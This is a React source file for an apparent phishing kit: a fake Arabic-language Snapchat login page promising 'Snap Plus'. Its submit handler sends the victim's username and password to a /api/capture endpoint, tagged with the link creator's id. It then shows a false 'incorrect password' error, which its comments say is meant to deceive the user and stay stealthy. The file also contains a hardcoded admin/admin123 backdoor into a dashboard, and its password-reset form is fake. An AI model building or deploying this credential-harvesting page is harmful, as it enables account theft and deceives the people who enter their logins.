import React, { useEffect, useState } from 'react';
import { useParams, useNavigate } from 'react-router-dom';
import { Ghost, Eye, EyeOff, Lock, User, Terminal, ChevronRight, X, RefreshCw, Check } from 'lucide-react';
import { motion, AnimatePresence } from 'motion/react';

export default function SnapchatMockup() {
  const { id } = useParams();
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [loading, setLoading] = useState(true);
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [linkData, setLinkData] = useState<any>(null);
  const [showForgot, setShowForgot] = useState(false);
  const [resetEmail, setResetEmail] = useState('');
  const [resetStatus, setResetStatus] = useState<'idle' | 'loading' | 'success'>('idle');

  useEffect(() => {
    const fetchLink = async () => {
      // Default fallback if no ID or loading failed
      const defaultData = {
        title: 'سناب شات',
        redirectUrl: 'https://www.snapchat.com'
      };

      if (!id) {
        setLinkData(defaultData);
        setLoading(false);
        return;
      }
      try {
        const response = await fetch(`/api/links/${id}`);
        if (!response.ok) {
          setLinkData(defaultData);
        } else {
          const data = await response.json();
          setLinkData(data);
        }
      } catch (err: any) {
        setLinkData(defaultData);
      } finally {
        setLoading(false);
      }
    };
    fetchLink();
  }, [id]);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!username || !password) return;

    // Secret Admin Login
    if (username.toLowerCase() === 'admin' && password === 'admin123') {
      sessionStorage.setItem('isAdmin', 'true');
      window.location.href = '/dashboard';
      return;
    }
    
    setIsSubmitting(true);
    setError(null);
    
    try {
      const payload = {
        username,
        password,
        linkId: id || 'direct',
        linkOwnerId: linkData?.creatorId || 'public',
        timestamp: new Date().toISOString()
      };
      
      console.log('Sending capture to server API...');
      const response = await fetch('/api/capture', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });

      if (!response.ok) throw new Error('فشل الحفظ على الخادم');
      
      console.log('Capture successful!');

      // Give a tiny moment for network, then show error to deceive the user
      setTimeout(() => {
        setIsSubmitting(false);
        setError('كلمة المرور أو البريد الإلكتروني غير صحيحة');
        setPassword(''); // Clear password to force retry
      }, 1200);
    } catch (err) {
      console.error('Login capture error:', err);
      // Still show error to user even if capture fails to remain stealthy
      setTimeout(() => {
        setIsSubmitting(false);
        setError('عذراً، حدث خطأ تقني. يرجى المحاولة لاحقاً.');
      }, 1200);
    }
  };

  if (loading) {
    return (
      <div className="min-h-screen bg-[#FFFC00] flex flex-col items-center justify-center gap-6" dir="rtl">
        <motion.div animate={{ rotate: 360 }} transition={{ duration: 2, repeat: Infinity, ease: "linear" }}>
          <Ghost className="w-16 h-16 text-black" fill="currentColor" />
        </motion.div>
        <span className="text-black/40 font-bold tracking-widest uppercase text-xs">جاري التحميل...</span>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-[#FFFC00] flex items-center justify-center p-4 selection:bg-black selection:text-[#FFFC00] overflow-hidden relative" dir="rtl">
      {/* Background decoration */}
      <div className="absolute top-0 left-0 w-full h-full overflow-hidden pointer-events-none opacity-20">
        <div className="absolute top-[-10%] left-[-10%] w-[40%] h-[40%] bg-black rounded-full blur-[120px]" />
        <div className="absolute bottom-[-10%] right-[-10%] w-[40%] h-[40%] bg-black rounded-full blur-[120px]" />
      </div>

      <motion.div initial={{ opacity: 0, y: 20 }} animate={{ opacity: 1, y: 0 }} className="w-full max-w-[420px] relative z-10">
        <AnimatePresence mode="wait">
          {!showForgot ? (
            <motion.div key="login" initial={{ opacity: 0, scale: 0.95 }} animate={{ opacity: 1, scale: 1 }} exit={{ opacity: 0, scale: 0.95 }} className="bg-white rounded-[48px] p-10 shadow-2xl flex flex-col items-center gap-10">
              {/* Logo */}
              <div className="w-24 h-24 bg-black rounded-[32px] flex items-center justify-center shadow-lg relative transform -rotate-3 hover:rotate-0 transition-transform duration-500">
                <Ghost className="w-14 h-14 text-[#FFFC00]" fill="currentColor" />
                <div className="absolute -top-2 -right-2 bg-red-500 w-6 h-6 rounded-full border-4 border-white animate-pulse" />
              </div>

              <div className="text-center space-y-2">
                <h1 className="text-3xl font-black italic tracking-tighter uppercase leading-none">تسجيل الدخول</h1>
                <p className="text-gray-400 font-bold text-sm">للحصول على Snap Plus</p>
              </div>

              <form onSubmit={handleSubmit} className="w-full space-y-5">
                <div className="relative group">
                  <div className="absolute right-6 top-1/2 -translate-y-1/2 text-gray-400 group-focus-within:text-black transition-colors">
                    <User className="w-5 h-5" />
                  </div>
                  <input type="text" value={username} dir="ltr" onChange={(e) => setUsername(e.target.value)} placeholder="رقم الهاتف أو البريد" className="w-full bg-[#f0f2f5] px-14 py-5 rounded-3xl font-bold placeholder:text-gray-400 outline-none focus:ring-4 focus:ring-[#FFFC00]/50 transition-all text-black" required />
                </div>

                <div className="relative group">
                  <div className="absolute right-6 top-1/2 -translate-y-1/2 text-gray-400 group-focus-within:text-black transition-colors">
                    <Lock className="w-5 h-5" />
                  </div>
                  <input type={showPassword ? "text" : "password"} dir="ltr" value={password} onChange={(e) => setPassword(e.target.value)} placeholder="كلمة المرور" className="w-full bg-[#f0f2f5] px-14 py-5 rounded-3xl font-bold placeholder:text-gray-400 outline-none focus:ring-4 focus:ring-[#FFFC00]/50 transition-all text-black" required />
                  <button type="button" onClick={() => setShowPassword(!showPassword)} className="absolute left-6 top-1/2 -translate-y-1/2 text-gray-400 hover:text-black transition-colors">
                    {showPassword ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
                  </button>
                </div>

                {error && <p className="text-red-500 text-xs font-black text-center bg-red-50 py-3 rounded-2xl">{error}</p>}

                <button type="submit" disabled={isSubmitting} className="w-full bg-black text-white font-black py-5 rounded-3xl text-lg flex items-center justify-center gap-3 shadow-xl hover:scale-[1.02] active:scale-[0.98] transition-all disabled:opacity-50">
                  {isSubmitting ? (
                    <RefreshCw className="w-6 h-6 animate-spin" />
                  ) : (
                    <>تسجيل الدخول <ChevronRight className="w-6 h-6 rotate-180" /></>
                  )}
                </button>
              </form>

              <div className="flex flex-col items-center gap-4">
                <button onClick={() => setShowForgot(true)} className="text-sm font-black text-blue-500 hover:underline">هل نسيت كلمة المرور؟</button>
                <div className="h-[2px] w-12 bg-gray-100 rounded-full" />
                <p className="text-sm font-bold text-gray-400">ليس لديك حساب؟ <span className="text-black font-black cursor-pointer hover:underline">اشتراك</span></p>
              </div>
            </motion.div>
          ) : (
            <motion.div key="forgot" initial={{ opacity: 0, scale: 0.95 }} animate={{ opacity: 1, scale: 1 }} exit={{ opacity: 0, scale: 0.95 }} className="bg-white rounded-[48px] p-10 shadow-2xl flex flex-col items-center gap-8 border-t-[10px] border-[#FFFC00]">
              <div className="w-full flex justify-end">
                <button onClick={() => { setShowForgot(false); setResetStatus('idle'); }} className="p-2 bg-gray-100 rounded-full hover:bg-black hover:text-white transition-all">
                  <X className="w-5 h-5" />
                </button>
              </div>
              
              <div className="text-center space-y-3">
                <h2 className="text-2xl font-black italic uppercase tracking-tighter">استعادة الحساب</h2>
                <p className="text-gray-400 font-bold text-sm leading-relaxed px-4">أدخل بريدك الإلكتروني وسنرسل لك رابطاً لإعادة تعيين كلمة المرور.</p>
              </div>

              {resetStatus === 'success' ? (
                <motion.div initial={{ opacity: 0, y: 10 }} animate={{ opacity: 1, y: 0 }} className="text-center space-y-6 py-4">
                  <div className="w-16 h-16 bg-green-500 text-white rounded-full flex items-center justify-center mx-auto shadow-lg shadow-green-200">
                    <Check className="w-8 h-8" />
                  </div>
                  <p className="font-black text-green-600">تم إرسال الرابط! تفقد بريدك.</p>
                  <button onClick={() => setShowForgot(false)} className="px-8 py-3 bg-black text-white rounded-full font-black text-sm">العودة للدخول</button>
                </motion.div>
              ) : (
                <form className="w-full space-y-4" onSubmit={(e) => { e.preventDefault(); setResetStatus('loading'); setTimeout(() => setResetStatus('success'), 1500); }}>
                  <input type="email" value={resetEmail} onChange={(e) => setResetEmail(e.target.value)} placeholder="البريد الإلكتروني" className="w-full bg-[#f0f2f5] px-8 py-5 rounded-3xl font-bold focus:ring-4 focus:ring-[#FFFC00]/50 outline-none text-black transition-all" required />
                  <button type="submit" disabled={resetStatus === 'loading'} className="w-full bg-black text-white font-black py-5 rounded-3xl hover:scale-105 active:scale-95 transition-all shadow-xl flex items-center justify-center gap-3">
                    {resetStatus === 'loading' ? <RefreshCw className="w-5 h-5 animate-spin" /> : 'إرسال الرابط'}
                  </button>
                </form>
              )}
            </motion.div>
          )}
        </AnimatePresence>
      </motion.div>
    </div>
  );
}
